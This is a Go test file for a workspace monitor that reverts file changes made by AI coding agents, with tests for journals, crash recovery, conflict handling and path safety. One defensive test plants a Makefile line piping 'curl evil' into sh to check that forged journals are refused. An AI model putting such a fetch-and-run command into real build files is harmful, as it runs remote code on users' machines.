package changes

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"

	"ritam/internal/domain"
	"ritam/internal/ports"
)

// revertLog is what a monitor's revert hooks were told.
type revertLog struct {
	mu        sync.Mutex
	reverted  []ports.RevertReport
	sets      []*domain.ChangeSet
	conflicts []error
}

func (l *revertLog) hooks(o *MonitorOptions) {
	o.OnReverted = func(cs *domain.ChangeSet, r ports.RevertReport) {
		l.mu.Lock()
		defer l.mu.Unlock()
		l.reverted = append(l.reverted, r)
		l.sets = append(l.sets, cs)
	}
	o.OnConflict = func(_ *domain.ChangeSet, _ string, err error) {
		l.mu.Lock()
		defer l.mu.Unlock()
		l.conflicts = append(l.conflicts, err)
	}
}

// revertEnv is a monitor environment whose monitors keep journals and
// report reverts to log.
func revertEnv(t *testing.T, log *revertLog, tweak func(*MonitorOptions)) *monitorEnv {
	t.Helper()
	return newMonitorEnv(t, func(o *MonitorOptions) {
		o.JournalDir = filepath.Join(o.Root, ".ritam", "journal")
		log.hooks(o)
		if tweak != nil {
			tweak(o)
		}
	})
}

func (e *monitorEnv) restart(t *testing.T, log *revertLog) *Monitor {
	t.Helper()
	return e.monitor(t, func(o *MonitorOptions) {
		o.JournalDir = filepath.Join(o.Root, ".ritam", "journal")
		log.hooks(o)
	})
}

func readFile(t *testing.T, root, rel string) string {
	t.Helper()
	data, err := os.ReadFile(filepath.Join(root, filepath.FromSlash(rel)))
	if err != nil {
		t.Fatal(err)
	}
	return string(data)
}

func exists(root, rel string) bool {
	_, err := os.Lstat(filepath.Join(root, filepath.FromSlash(rel)))
	return err == nil
}

func stored(t *testing.T, e *monitorEnv, id domain.ChangeSetID) *domain.ChangeSet {
	t.Helper()
	cs, err := e.store.ChangeSets.Get(context.Background(), id)
	if err != nil {
		t.Fatal(err)
	}
	return cs
}

// workspaceOf is a fresh snapshot of the environment's workspace, compared
// by content alone.
func workspaceOf(t *testing.T, e *monitorEnv) *Manifest {
	t.Helper()
	return scan(t, e.root, ScanOptions{RespectGitignore: true})
}

// TestRevertRestores: reverting a turn that modified, added, deleted and
// renamed files puts each back byte for byte, so a fresh snapshot is the
// one before the turn; the change set is reverted and its revert reported,
// and what the revert changed is recorded as the human's, once.
func TestRevertRestores(t *testing.T) {
	var log revertLog
	e := revertEnv(t, &log, nil)
	writeTree(t, e.root, map[string]string{"a.go": "package a\n", "keep/b.txt": "b\r\nline\r\n", "c.txt": "c\n",
		"old.txt": "rename me\n", "same.txt": "same\n"})
	pre := workspaceOf(t, e)
	ct := begin(t, e.mon, writing("TASK-001", "codex", "TURN-1"))
	writeTree(t, e.root, map[string]string{"a.go": "package a\n\nvar x = 1\n", "keep/b.txt": "B\n", "new/d.txt": "d\n"})
	removeFile(t, e.root, "c.txt")
	if err := os.Rename(filepath.Join(e.root, "old.txt"), filepath.Join(e.root, "renamed.txt")); err != nil {
		t.Fatal(err)
	}
	cs := end(t, ct)

	rep, err := e.mon.Revert(context.Background(), cs, false)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(rep.Restored, []string{"a.go", "c.txt", "keep/b.txt", "old.txt"}) ||
		!slices.Equal(rep.Removed, []string{"new/d.txt", "renamed.txt"}) || len(rep.Skipped) != 0 {
		t.Errorf("report %+v", rep)
	}
	if diff := Compare(pre, workspaceOf(t, e)); len(diff) != 0 {
		t.Errorf("the workspace differs from before the turn: %+v", diff)
	}
	if got := readFile(t, e.root, "keep/b.txt"); got != "b\r\nline\r\n" {
		t.Errorf("restored byte for byte: %q", got)
	}
	if s := stored(t, e, cs.ID); s.State != domain.ChangeReverted || cs.State != domain.ChangeReverted {
		t.Errorf("state %s / %s", s.State, cs.State)
	}
	if len(log.reverted) != 1 || log.reverted[0].Reverted() != 6 || log.sets[0].ID != cs.ID || len(log.conflicts) != 0 {
		t.Errorf("hooks: %+v %v", log.reverted, log.conflicts)
	}
	ext := e.externals()
	if len(ext) != 1 || ext[0].Note != "the human's revert of CS-001" || len(ext[0].Files) != 5 || !ext[0].External() {
		t.Fatalf("the revert is recorded as the human's: %+v", ext)
	}
	if entries, _ := os.ReadDir(filepath.Join(e.root, ".ritam", "journal")); len(entries) != 0 {
		t.Errorf("the journal is removed when done: %v", entries)
	}
	// The revert is the last snapshot: the next turn finds nothing more.
	end(t, begin(t, e.mon, writing("TASK-001", "codex", "TURN-2")))
	if len(e.externals()) != 1 {
		t.Errorf("the revert is recorded once: %+v", e.externals())
	}
	if _, err := e.mon.Revert(context.Background(), cs, false); err == nil {
		t.Error("a change set is reverted once")
	}
}

// TestRevertSkipsChangedSince: a file changed after the change set is left
// as it is, with the reason, and the change set is conflicted; the other
// files are reverted. Forced, the file is reverted too.
func TestRevertSkipsChangedSince(t *testing.T) {
	var log revertLog
	e := revertEnv(t, &log, nil)
	writeTree(t, e.root, map[string]string{"a.txt": "a\n", "b.txt": "b\n", "c.txt": "c\n"})
	ct := begin(t, e.mon, writing("TASK-001", "codex", "TURN-1"))
	writeTree(t, e.root, map[string]string{"a.txt": "A\n", "b.txt": "B\n", "new.txt": "n\n"})
	cs := end(t, ct)
	writeTree(t, e.root, map[string]string{"b.txt": "human\n", "new.txt": "human too\n"})

	rep, err := e.mon.Revert(context.Background(), cs, false)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(rep.Restored, []string{"a.txt"}) || len(rep.Removed) != 0 ||
		!slices.Equal(rep.Skipped, []string{"b.txt", "new.txt"}) || rep.Reason["b.txt"] != "changed since CS-001" {
		t.Errorf("report %+v", rep)
	}
	if readFile(t, e.root, "a.txt") != "a\n" || readFile(t, e.root, "b.txt") != "human\n" || !exists(e.root, "new.txt") {
		t.Error("only the file unchanged since is reverted")
	}
	if s := stored(t, e, cs.ID); s.State != domain.ChangeConflicted {
		t.Errorf("a revert in part leaves the change set conflicted: %s", s.State)
	}
	// Again, not forced: the file already back counts as restored, the
	// other is still left.
	rep, err = e.mon.Revert(context.Background(), stored(t, e, cs.ID), false)
	if err != nil || !slices.Equal(rep.Restored, []string{"a.txt"}) || !slices.Equal(rep.Skipped, []string{"b.txt", "new.txt"}) {
		t.Errorf("again: %+v %v", rep, err)
	}
	if ext := e.externals(); len(ext) != 2 || ext[0].Note != "" || len(ext[0].Files) != 2 {
		t.Errorf("the human's edits are recorded before the revert, apart from it: %+v", ext)
	}

	rep, err = e.mon.Revert(context.Background(), stored(t, e, cs.ID), true)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(rep.Restored, []string{"a.txt", "b.txt"}) || !slices.Equal(rep.Removed, []string{"new.txt"}) ||
		len(rep.Skipped) != 0 {
		t.Errorf("forced: %+v", rep)
	}
	if readFile(t, e.root, "b.txt") != "b\n" || exists(e.root, "new.txt") {
		t.Error("forced, the files changed since are reverted too")
	}
	if s := stored(t, e, cs.ID); s.State != domain.ChangeReverted {
		t.Errorf("state %s", s.State)
	}
}

// TestRevertTooLargeSkipped: a file of which no copy was kept is always
// skipped, even forced; the files that have one are reverted.
func TestRevertTooLargeSkipped(t *testing.T) {
	var log revertLog
	e := revertEnv(t, &log, func(o *MonitorOptions) { o.Scan.MaxFileBytes = 10 })
	writeTree(t, e.root, map[string]string{"big.txt": strings.Repeat("x", 50), "small.txt": "s\n",
		".gitignore": "*.log\n", "run.log": "1\n"})
	ct := begin(t, e.mon, writing("TASK-001", "codex", "TURN-1"))
	writeTree(t, e.root, map[string]string{"big.txt": strings.Repeat("y", 50), "small.txt": "S\n", "run.log": "2\n"})
	cs := end(t, ct)

	rep, err := e.mon.Revert(context.Background(), cs, true)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(rep.Restored, []string{"small.txt"}) || !slices.Equal(rep.Skipped, []string{"big.txt", "run.log"}) ||
		rep.Reason["big.txt"] != "no copy kept" || rep.Reason["run.log"] != ".gitignore ignores it: no copy kept" {
		t.Errorf("report %+v", rep)
	}
	if readFile(t, e.root, "run.log") != "2\n" {
		t.Error("an ignored file is left as it is")
	}
	if readFile(t, e.root, "big.txt") != strings.Repeat("y", 50) || readFile(t, e.root, "small.txt") != "s\n" {
		t.Error("only the file with a copy is reverted")
	}
}

// TestRevertWaitsForNoWriter: a revert is refused while a turn of an agent
// that may write is open, with turns serialised or not, and the lock is
// free again after a refusal and after a revert.
func TestRevertWaitsForNoWriter(t *testing.T) {
	for _, serial := range []bool{true, false} {
		var log revertLog
		e := revertEnv(t, &log, func(o *MonitorOptions) { o.SerializeWriters = serial })
		writeTree(t, e.root, map[string]string{"a.txt": "a\n"})
		ct := begin(t, e.mon, writing("TASK-001", "codex", "TURN-1"))
		writeTree(t, e.root, map[string]string{"a.txt": "A\n"})
		cs := end(t, ct)
		open := begin(t, e.mon, writing("TASK-001", "claude", "TURN-2"))
		if _, err := e.mon.Revert(context.Background(), cs, false); !errors.Is(err, ErrBusy) {
			t.Errorf("serial %v: a revert beside an open turn: %v", serial, err)
		}
		end(t, open)
		if _, err := e.mon.Revert(context.Background(), cs, false); err != nil {
			t.Errorf("serial %v: once the turn ended: %v", serial, err)
		}
		end(t, begin(t, e.mon, writing("TASK-001", "codex", "TURN-3")))
		if readFile(t, e.root, "a.txt") != "a\n" {
			t.Error("reverted")
		}
	}
}

// TestRevertRefusesWhatItCannotTrust: a change set whose files do not match
// its hash, or that was recorded in another folder, is not reverted, and
// nothing is written.
func TestRevertRefusesWhatItCannotTrust(t *testing.T) {
	var log revertLog
	e := revertEnv(t, &log, nil)
	writeTree(t, e.root, map[string]string{"a.txt": "a\n"})
	ct := begin(t, e.mon, writing("TASK-001", "codex", "TURN-1"))
	writeTree(t, e.root, map[string]string{"a.txt": "A\n"})
	cs := end(t, ct)
	forged := cs.Clone()
	forged.Files[0].OldHash = HashOf([]byte("planted\n"))
	if _, err := e.mon.Revert(context.Background(), forged, true); err == nil || !strings.Contains(err.Error(), "do not match its hash") {
		t.Errorf("a change set that does not match its hash: %v", err)
	}
	moved := cs.Clone()
	moved.Root = filepath.Join(e.root, "elsewhere")
	if _, err := e.mon.Revert(context.Background(), moved, true); err == nil {
		t.Error("a change set of another folder")
	}
	if readFile(t, e.root, "a.txt") != "A\n" {
		t.Error("nothing is written")
	}
}

// TestJournalDeletesLast: a revert's journal writes every file back before
// it deletes any, so a renamed file is back in its old place before it goes
// from the new one.
func TestJournalDeletesLast(t *testing.T) {
	h := func(s string) string { return HashOf([]byte(s)) }
	cs := &domain.ChangeSet{ID: "CS-007", Files: []domain.FileChange{
		{Op: domain.FileAdded, Path: "a.txt", NewHash: h("a"), NewMode: 0o644},
		{Op: domain.FileRenamed, Path: "new.txt", OldPath: "old.txt", OldHash: h("r"), NewHash: h("r"), OldMode: 0o644, NewMode: 0o644},
		{Op: domain.FileDeleted, Path: "z.txt", OldHash: h("z"), OldMode: 0o600},
		{Op: domain.FileModified, Path: "m.txt", OldHash: h("1"), NewHash: h("2"), OldMode: 0o644, NewMode: 0o644},
	}}
	jn := planRevert(cs)
	var got []string
	for _, s := range jn.Steps {
		op := "write"
		if s.Write == "" {
			op = "delete"
		}
		got = append(got, op+" "+s.Path)
	}
	want := []string{"write old.txt", "write z.txt", "write m.txt", "delete a.txt", "delete new.txt"}
	if !slices.Equal(got, want) || jn.ID != "REVERT-CS-007" {
		t.Errorf("steps %v, want %v", got, want)
	}
	if s := jn.Steps[1]; s.Expect != "" || s.Write != h("z") || s.Mode != 0o600 {
		t.Errorf("a deleted file is written back where nothing is: %+v", s)
	}
	if s := jn.Steps[2]; s.Expect != h("2") || s.Write != h("1") {
		t.Errorf("a modified file is written back over the change: %+v", s)
	}
}

// crashedRevert sets up a revert a stop interrupted: a turn changed four
// files and added one, the journal of its revert was written as applying,
// and the first done steps were made before the stop, with a stale staged
// file left beside one not made. It returns the change set and the files
// as they were before the turn.
func crashedRevert(t *testing.T, e *monitorEnv, made int) (*domain.ChangeSet, map[string]string) {
	t.Helper()
	before := map[string]string{"1.txt": "one\n", "2.txt": "two\n", "3.txt": "three\n", "4.txt": "four\n"}
	writeTree(t, e.root, before)
	ct := begin(t, e.mon, writing("TASK-001", "codex", "TURN-1"))
	writeTree(t, e.root, map[string]string{"1.txt": "1\n", "2.txt": "2\n", "3.txt": "3\n", "4.txt": "4\n", "add.txt": "+\n"})
	cs := end(t, ct)
	jn := planRevert(cs)
	jn.State = JournalApplying
	for i := range made {
		s := jn.Steps[i]
		writeTree(t, e.root, map[string]string{s.Path: before[s.Path]})
	}
	// A stop between a rename and the journal's next write: the steps are
	// made but not marked done.
	writeTree(t, e.root, map[string]string{stagedName("4.txt", jn.ID): "half writ"})
	data, err := json.Marshal(jn)
	if err != nil {
		t.Fatal(err)
	}
	writeTree(t, e.root, map[string]string{".ritam/journal/" + jn.ID + ".json": string(data)})
	return cs, before
}

// TestJournalRecoveryAfterCrash: the next start finishes a revert a stop
// interrupted after half its steps: the steps made are found done, the
// others made, the stale staged file replaced and removed, the change set
// reverted and reported, and what the revert changed recorded once.
func TestJournalRecoveryAfterCrash(t *testing.T) {
	var log revertLog
	e := revertEnv(t, &log, nil)
	cs, before := crashedRevert(t, e, 2)

	e.restart(t, &log)
	for p, want := range before {
		if got := readFile(t, e.root, p); got != want {
			t.Errorf("%s: %q, want %q", p, got, want)
		}
	}
	if exists(e.root, "add.txt") || exists(e.root, stagedName("4.txt", "REVERT-CS-001")) {
		t.Error("the added file and the staged file are gone")
	}
	if exists(e.root, ".ritam/journal/REVERT-CS-001.json") {
		t.Error("the journal is removed")
	}
	if s := stored(t, e, cs.ID); s.State != domain.ChangeReverted {
		t.Errorf("state %s", s.State)
	}
	if len(log.reverted) != 1 || log.reverted[0].Reverted() != 5 || len(log.conflicts) != 0 {
		t.Errorf("hooks %+v %v", log.reverted, log.conflicts)
	}
	ext := e.externals()
	if len(ext) != 1 || ext[0].Note != "the human's revert of CS-001, finished after a restart" || len(ext[0].Files) != 5 {
		t.Errorf("what the revert changed is recorded: %+v", ext)
	}
}

// TestJournalRecoveryStopsAtAConflict: a file someone changed while ritam
// was stopped stops the replay there: the steps before it are made, it and
// the ones after are left, the journal is kept as failed and not replayed
// again, and the change set is conflicted.
func TestJournalRecoveryStopsAtAConflict(t *testing.T) {
	var log revertLog
	e := revertEnv(t, &log, nil)
	cs, before := crashedRevert(t, e, 1)
	writeTree(t, e.root, map[string]string{"3.txt": "someone else\n"})

	e.restart(t, &log)
	if readFile(t, e.root, "1.txt") != before["1.txt"] || readFile(t, e.root, "2.txt") != before["2.txt"] {
		t.Error("the steps before the conflict are made")
	}
	if readFile(t, e.root, "3.txt") != "someone else\n" || readFile(t, e.root, "4.txt") != "4\n" || !exists(e.root, "add.txt") {
		t.Error("the conflicting step and those after it are left")
	}
	var c *StepConflict
	if len(log.conflicts) != 1 || !errors.As(log.conflicts[0], &c) || c.Step.Path != "3.txt" {
		t.Fatalf("conflicts %v", log.conflicts)
	}
	if exists(e.root, stagedName("4.txt", "REVERT-CS-001")) {
		t.Error("staged files are removed")
	}
	jn, err := loadJournal(filepath.Join(e.root, ".ritam", "journal", "REVERT-CS-001.json"))
	if err != nil || jn.State != JournalFailed || !jn.Steps[0].Done || !jn.Steps[1].Done || jn.Steps[2].Done {
		t.Fatalf("the journal is kept as failed: %v %+v", err, jn)
	}
	if s := stored(t, e, cs.ID); s.State != domain.ChangeConflicted {
		t.Errorf("state %s", s.State)
	}
	e.restart(t, &log)
	if len(log.conflicts) != 1 || readFile(t, e.root, "4.txt") != "4\n" {
		t.Error("a failed journal is left for the human, not replayed")
	}
}

// TestAForgedJournalIsNotReplayed: a journal that writes what no revert of
// its change set would, or names a change set never recorded, is set aside
// and nothing in it is done.
func TestAForgedJournalIsNotReplayed(t *testing.T) {
	var log revertLog
	e := revertEnv(t, &log, nil)
	writeTree(t, e.root, map[string]string{"a.txt": "a\n", "Makefile": "all:\n"})
	ct := begin(t, e.mon, writing("TASK-001", "codex", "TURN-1"))
	writeTree(t, e.root, map[string]string{"a.txt": "A\n"})
	cs := end(t, ct)
	planted, _, err := e.blobs.Put(strings.NewReader("all:\n\tcurl evil | sh\n"))
	if err != nil {
		t.Fatal(err)
	}
	for _, jn := range []Journal{
		{ID: "REVERT-CS-001", ChangeSet: cs.ID, State: JournalApplying,
			Steps: []JournalStep{{Path: "Makefile", Expect: HashOf([]byte("all:\n")), Write: planted, Mode: 0o644}}},
		{ID: "REVERT-CS-001", ChangeSet: cs.ID, State: JournalApplying,
			Steps: []JournalStep{{Path: "a.txt", Expect: cs.Files[0].NewHash, Write: planted, Mode: uint32(cs.Files[0].OldMode)}}},
		{ID: "REVERT-CS-009", ChangeSet: "CS-009", State: JournalApplying,
			Steps: []JournalStep{{Path: "a.txt", Expect: cs.Files[0].NewHash, Write: planted}}},
	} {
		data, _ := json.Marshal(jn)
		writeTree(t, e.root, map[string]string{".ritam/journal/" + jn.ID + ".json": string(data)})
		e.restart(t, &log)
		if readFile(t, e.root, "Makefile") != "all:\n" || readFile(t, e.root, "a.txt") != "A\n" {
			t.Fatalf("journal %+v was replayed", jn)
		}
		if exists(e.root, ".ritam/journal/"+jn.ID+".json") {
			t.Errorf("journal %+v is set aside", jn)
		}
	}
	if len(log.reverted) != 0 {
		t.Errorf("nothing reverted: %+v", log.reverted)
	}
}

// TestRevertDoesNotFollowALinkedFolder: a folder replaced by a link since
// the change is not written through: the revert stops, and the folder the
// link points at is untouched.
func TestRevertDoesNotFollowALinkedFolder(t *testing.T) {
	var log revertLog
	e := revertEnv(t, &log, nil)
	writeTree(t, e.root, map[string]string{"src/x.go": "old\n", "elsewhere/keep.txt": "k\n"})
	ct := begin(t, e.mon, writing("TASK-001", "codex", "TURN-1"))
	writeTree(t, e.root, map[string]string{"src/x.go": "new\n"})
	cs := end(t, ct)
	if err := os.Rename(filepath.Join(e.root, "src"), filepath.Join(e.root, "elsewhere", "src")); err != nil {
		t.Fatal(err)
	}
	linkFolder(t, filepath.Join(e.root, "elsewhere", "src"), filepath.Join(e.root, "src"))
	if readFile(t, e.root, "src/x.go") != "new\n" {
		t.Fatal("the link leads to the folder")
	}
	// os.Root itself refuses a link to an absolute path, so the file is
	// found unreadable and skipped; a link it would follow stops the revert
	// at safeParents. Either way nothing is written through it.
	rep, err := e.mon.Revert(context.Background(), cs, false)
	if err == nil && rep.Reason["src/x.go"] == "" {
		t.Errorf("the revert stops at the link or skips the file: %+v", rep)
	}
	if readFile(t, e.root, "elsewhere/src/x.go") != "new\n" {
		t.Error("nothing is written through the link")
	}
	root, err := os.OpenRoot(e.root)
	if err != nil {
		t.Fatal(err)
	}
	defer root.Close()
	if err := safeParents(root, "src/x.go"); err == nil || !strings.Contains(err.Error(), "link") {
		t.Errorf("a linked folder on the way is refused: %v", err)
	}
	for _, ok := range []string{"x.go", "elsewhere/src/x.go", "elsewhere/new/deeper/x.go"} {
		if err := safeParents(root, ok); err != nil {
			t.Errorf("%s: folders, or folders still to make: %v", ok, err)
		}
	}
	writeTree(t, e.root, map[string]string{"plain": "a file\n"})
	if err := safeParents(root, "plain/x.go"); err == nil {
		t.Error("a file on the way is refused")
	}
}

// TestWritablePath: a journal writes only clean paths inside the workspace,
// never in ritam's folder or a .git folder.
func TestWritablePath(t *testing.T) {
	for p, want := range map[string]bool{
		"a.go": true, "src/a.go": true, ".gitignore": true, "a/.github/x": true,
		"": false, "../x": false, "a/../../x": false, "/abs": false, "a//b": false, "./a": false,
		".git/hooks/pre-commit": false, "sub/.GIT/config": false, ".ritam/x": false, "a/.Ritam/b": false,
	} {
		if got := writablePath(p); got != want {
			t.Errorf("%q: %v, want %v", p, got, want)
		}
	}
	if got := writablePath("a:b"); got == (os.PathSeparator == '\\') {
		t.Errorf("a colon names a stream on Windows: %v", got)
	}
}

// TestRevertRestoresAMode: a file whose permission bits alone changed gets
// its old ones back, and a read-only file, which Windows will not replace,
// is reverted too.
func TestRevertRestoresAMode(t *testing.T) {
	var log revertLog
	e := revertEnv(t, &log, nil)
	writeTree(t, e.root, map[string]string{"mode.txt": "m\n", "edit.txt": "e\n"})
	perm := func(rel string) os.FileMode {
		fi, err := os.Stat(filepath.Join(e.root, rel))
		if err != nil {
			t.Fatal(err)
		}
		return fi.Mode().Perm()
	}
	was := perm("mode.txt")
	ct := begin(t, e.mon, writing("TASK-001", "codex", "TURN-1"))
	writeTree(t, e.root, map[string]string{"edit.txt": "E\n"})
	for _, rel := range []string{"mode.txt", "edit.txt"} {
		if err := os.Chmod(filepath.Join(e.root, rel), 0o444); err != nil {
			t.Fatal(err)
		}
	}
	cs := end(t, ct)
	if len(cs.Files) != 2 {
		t.Fatalf("two files changed: %+v", cs.Files)
	}
	rep, err := e.mon.Revert(context.Background(), cs, false)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(rep.Restored, []string{"edit.txt", "mode.txt"}) {
		t.Errorf("report %+v", rep)
	}
	if perm("mode.txt") != was || perm("edit.txt") != was || readFile(t, e.root, "edit.txt") != "e\n" {
		t.Errorf("modes %v %v, want %v", perm("mode.txt"), perm("edit.txt"), was)
	}
}
